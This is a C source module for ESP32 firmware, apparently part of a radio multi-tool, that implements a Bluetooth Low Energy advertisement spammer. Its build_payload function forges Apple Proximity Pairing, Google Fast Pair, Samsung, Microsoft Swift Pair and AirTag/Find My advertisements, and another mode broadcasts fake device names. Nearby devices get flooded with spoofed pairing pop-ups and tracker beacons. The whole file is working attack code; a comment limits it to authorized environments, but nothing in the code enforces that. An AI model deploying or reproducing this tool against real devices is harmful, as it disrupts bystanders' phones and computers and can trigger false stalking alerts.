#include "mod_ble_spam.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "host/ble_hs.h"
#include "host/util/util.h"

#include "chimera_radio.h"
#include "chimera_settings.h"
#include "mod_ble_scan.h"
#include "sysmon.h"

#define SPAM_TASK_STACK 3072
#define SPAM_TASK_PRIO  5

static const char *TAG = "ble_spam";

static portMUX_TYPE s_lock = portMUX_INITIALIZER_UNLOCKED;
static mod_ble_spam_status_t s_st;
static volatile bool s_cancel = false;
static volatile bool s_busy = false;
static TaskHandle_t s_task = NULL;
static uint8_t s_mode = 0;
static uint16_t s_secs = 30;

void mod_ble_spam_get_status(mod_ble_spam_status_t *out)
{
    portENTER_CRITICAL(&s_lock);
    *out = s_st;
    portEXIT_CRITICAL(&s_lock);
}

void mod_ble_spam_configure(uint8_t mode, uint16_t secs)
{
    s_mode = (mode <= 6) ? mode : 0;
    s_secs = secs;
    portENTER_CRITICAL(&s_lock);
    s_st.mode = s_mode;
    s_st.secs = secs;
    portEXIT_CRITICAL(&s_lock);
}

static size_t build_payload(int brand, uint8_t *p, size_t cap)
{
    memset(p, 0, cap);
    if (brand == 0) {
        /* Apple 邻近配对（Proximity Pairing）广播：company 0x004C, type 0x07 */
        static const uint8_t models[][2] = { {0x0E, 0x20}, {0x0A, 0x20}, {0x1E, 0x20}, {0x12, 0x20} };
        p[0] = 0x4C; p[1] = 0x00;
        p[2] = 0x07; p[3] = 0x19;
        p[4] = 0x02; p[5] = 0x20;
        int m = (int)(esp_random() & 3u);
        p[6] = models[m][0];
        p[7] = models[m][1];
        for (int i = 8; i < 22; i++) {
            p[i] = (uint8_t)(esp_random() & 0xffu);
        }
        return 22;
    }
    if (brand == 1) {
        /* Android Fast Pair 风格：company 0x00E0 (Google) */
        p[0] = 0xE0; p[1] = 0x00;
        p[2] = 0x01; p[3] = 0x00;
        for (int i = 4; i < 18; i++) {
            p[i] = (uint8_t)(esp_random() & 0xffu);
        }
        return 18;
    }
    if (brand == 2) {
        /* Samsung Easy Setup 风格：company 0x0075 */
        p[0] = 0x75; p[1] = 0x00;
        p[2] = 0x01; p[3] = 0x00;
        p[4] = 0x02; p[5] = 0x00;
        for (int i = 6; i < 20; i++) {
            p[i] = (uint8_t)(esp_random() & 0xffu);
        }
        return 20;
    }
    if (brand == 3) {
        /* Windows Swift Pair 风格：company 0x0006 (Microsoft) */
        p[0] = 0x06; p[1] = 0x00;
        p[2] = 0x03; p[3] = 0x00;
        p[4] = 0x80;
        for (int i = 5; i < 14; i++) {
            p[i] = (uint8_t)(esp_random() & 0xffu);
        }
        return 14;
    }
    if (brand == 5) {
        /* Apple Find My / AirTag 风格：company 0x004C, type 0x12, len 0x19（随机密钥部分） */
        p[0] = 0x4C; p[1] = 0x00;
        p[2] = 0x12; p[3] = 0x19;
        p[4] = 0x00; p[5] = 0x00;
        for (int i = 6; i < 26; i++) {
            p[i] = (uint8_t)(esp_random() & 0xffu);
        }
        return 26;
    }
    /* 随机厂商 */
    for (int i = 0; i < 18; i++) {
        p[i] = (uint8_t)(esp_random() & 0xffu);
    }
    return 18;
}

static int spam_gap_event(struct ble_gap_event *event, void *arg)
{
    (void)event;
    (void)arg;
    return 0;
}

static void spam_task(void *arg)
{
    (void)arg;

    /* 等 NimBLE host 同步（ble.scan 初始化过的 host；首次也会初始化） */
    int waited = 0;
    while (!ble_hs_synced() && waited < 300) {
        vTaskDelay(pdMS_TO_TICKS(10));
        waited++;
    }
    if (!ble_hs_synced()) {
        ESP_LOGE(TAG, "NimBLE host not synced");
        goto fail;
    }

    uint8_t own_addr_type = BLE_OWN_ADDR_PUBLIC;
    if (ble_hs_id_infer_auto(0, &own_addr_type) != 0) {
        own_addr_type = BLE_OWN_ADDR_PUBLIC;
    }

    struct ble_gap_adv_params adv;
    memset(&adv, 0, sizeof(adv));
    adv.conn_mode = BLE_GAP_CONN_MODE_NON;
    adv.disc_mode = BLE_GAP_DISC_MODE_NON;
    adv.itvl_min = 0x0020;
    adv.itvl_max = 0x0030;

    int64_t end_us = s_secs ? (esp_timer_get_time() + (int64_t)s_secs * 1000000LL) : 0;
    bool adv_on = false;
    int idx = 0;
    uint8_t payload[28];

    chimera_settings_t sc;
    chimera_settings_load(&sc);
    uint16_t spam_ms = (sc.ble_spam_ms >= 10 && sc.ble_spam_ms <= 1000) ? sc.ble_spam_ms : 100;
    bool thermal_stop = false;

    while (!s_cancel && (end_us == 0 || esp_timer_get_time() < end_us)) {
        /* 热保护（v0.13.2）：>=80°C 间隔 x4 降速，>=90°C 中止 BLE 广播任务 */
        sysmon_thermal_action_t th = sysmon_thermal_guard(NULL);
        if (th == SYSMON_THERMAL_STOP) {
            thermal_stop = true;
            break;
        }
        int brand;
        if (s_mode == 0) {
            brand = idx % 5;
        } else if (s_mode == 5) {
            brand = 5; /* AirTag / FindMy 风格 */
        } else if (s_mode == 6) {
            brand = 6; /* 随机设备名广播 */
        } else {
            brand = (int)((s_mode - 1) % 5);
        }
        idx++;

        struct ble_hs_adv_fields fields;
        memset(&fields, 0, sizeof(fields));
        fields.flags = BLE_HS_ADV_F_DISC_GEN | BLE_HS_ADV_F_BREDR_UNSUP;
        char dev_name[26];
        if (brand == 6) {
            static const char *const names[] = {
                "AirPods Pro", "JBL Flip 6", "Mi Band 8", "Galaxy Buds3", "SoundCore 3",
                "Car Multimedia", "BLE Keyboard", "Smart Watch", "Pixel Buds", "ThinkPad Mouse",
                "Redmi Buds 5", "FreeBuds 6i",
            };
            int ni = (int)(esp_random() % (sizeof(names) / sizeof(names[0])));
            snprintf(dev_name, sizeof(dev_name), "%s-%02X", names[ni], (unsigned)(esp_random() & 0xffu));
            fields.name = (const uint8_t *)dev_name;
            fields.name_len = (uint8_t)strlen(dev_name);
            fields.name_is_complete = 1;
        } else {
            size_t plen = build_payload(brand, payload, sizeof(payload));
            if (plen > 26) {
                plen = 26;
            }
            fields.mfg_data = payload;
            fields.mfg_data_len = (uint8_t)plen;
        }

        if (adv_on) {
            (void)ble_gap_adv_stop();
            adv_on = false;
        }
        int rc = ble_gap_adv_set_fields(&fields);
        if (rc == 0) {
            rc = ble_gap_adv_start(own_addr_type, NULL, BLE_HS_FOREVER, &adv, spam_gap_event, NULL);
            if (rc == 0) {
                adv_on = true;
                portENTER_CRITICAL(&s_lock);
                s_st.sent++;
                portEXIT_CRITICAL(&s_lock);
            } else {
                portENTER_CRITICAL(&s_lock);
                s_st.errors++;
                portEXIT_CRITICAL(&s_lock);
            }
        } else {
            portENTER_CRITICAL(&s_lock);
            s_st.errors++;
            portEXIT_CRITICAL(&s_lock);
        }
        vTaskDelay(pdMS_TO_TICKS(spam_ms * ((th == SYSMON_THERMAL_THROTTLE) ? 4 : 1)));
    }

    if (adv_on) {
        (void)ble_gap_adv_stop();
    }
    if (thermal_stop) {
        printf("EVT:ble.spam.thermal:{\"state\":\"stopped\"}\n");
    }
    bool cancelled = s_cancel || thermal_stop;
    {
        uint32_t sent_total, errors_total;
        portENTER_CRITICAL(&s_lock);
        sent_total = s_st.sent;
        errors_total = s_st.errors;
        portEXIT_CRITICAL(&s_lock);
        printf("EVT:ble.spam.stat:{\"sent\":%lu,\"errors\":%lu}\n",
               (unsigned long)sent_total, (unsigned long)errors_total);
    }
    /* 先在本任务清 cancel/状态，再释放 busy；旧任务不会在释放 busy 后覆盖新任务的状态 */
    portENTER_CRITICAL(&s_lock);
    s_st.running = false;
    s_st.done = true;
    s_cancel = false;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:task.state:{\"tool\":\"ble.spam\",\"state\":\"%s\"}\n",
           cancelled ? "cancelled" : "done");
    chimera_radio_release("ble.spam");
    portENTER_CRITICAL(&s_lock);
    s_busy = false;
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
    return;

fail:
    portENTER_CRITICAL(&s_lock);
    s_st.running = false;
    s_st.done = true;
    s_cancel = false;
    portEXIT_CRITICAL(&s_lock);
    printf("EVT:task.state:{\"tool\":\"ble.spam\",\"state\":\"error\"}\n");
    chimera_radio_release("ble.spam");
    portENTER_CRITICAL(&s_lock);
    s_busy = false;
    s_task = NULL;
    portEXIT_CRITICAL(&s_lock);
    vTaskDelete(NULL);
}

static esp_err_t spam_run(int argc, char **argv)
{
    /* CLI: run ble.spam [mode 0-6] [secs] [--authorized] */
    if (argc >= 1 && argv[0][0] >= '0' && argv[0][0] <= '9') {
        long mode = strtol(argv[0], NULL, 10);
        long secs = s_secs;
        if (argc >= 2 && argv[1][0] >= '0' && argv[1][0] <= '9') {
            secs = strtol(argv[1], NULL, 10);
        }
        if (mode < 0 || mode > 6 || secs < 0 || secs > 3600) {
            printf("usage: run ble.spam [mode 0-6] [secs] [--authorized]\n");
            return ESP_ERR_INVALID_ARG;
        }
        mod_ble_spam_configure((uint8_t)mode, (uint16_t)secs);
    }

    if (s_busy) {
        return ESP_ERR_INVALID_STATE;
    }
    esp_err_t err = mod_ble_ensure_init();
    if (err != ESP_OK) {
        return err;
    }
    if (!chimera_radio_claim("ble.spam")) {
        return ESP_ERR_INVALID_STATE;
    }

    portENTER_CRITICAL(&s_lock);
    if (s_busy) {
        portEXIT_CRITICAL(&s_lock);
        return ESP_ERR_INVALID_STATE;
    }
    s_busy = true;
    s_cancel = false;
    s_st.running = true;
    s_st.done = false;
    s_st.sent = 0;
    s_st.errors = 0;
    portEXIT_CRITICAL(&s_lock);

    if (xTaskCreate(spam_task, "ble_spam", SPAM_TASK_STACK, NULL, SPAM_TASK_PRIO, &s_task) != pdPASS) {
        portENTER_CRITICAL(&s_lock);
        s_busy = false;
        s_st.running = false;
        portEXIT_CRITICAL(&s_lock);
        chimera_radio_release("ble.spam");
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

esp_err_t mod_ble_spam_stop(void)
{
    if (!s_busy) {
        return ESP_OK;
    }
    s_cancel = true;
    return ESP_OK;
}

static esp_err_t spam_status(char *out, size_t out_len)
{
    const char *state = s_busy ? (s_cancel ? "stopping" : "running") : (s_st.done ? "done" : "idle");
    snprintf(out, out_len, "%s", state);
    return ESP_OK;
}

const chimera_tool_t chimera_tool_ble_spam = {
    .name = "ble.spam",
    .summary = "BLE 广播刷屏（Apple/Android/Samsung/Windows/AirTag/随机名，mode 0-6，仅授权环境）",
    .category = CHIMERA_CAT_BLE,
    .caps = CHIMERA_CAP_BLE | CHIMERA_CAP_ACTIVE,
    .init = NULL,
    .run = spam_run,
    .stop = mod_ble_spam_stop,
    .status = spam_status,
    .deinit = NULL,
};
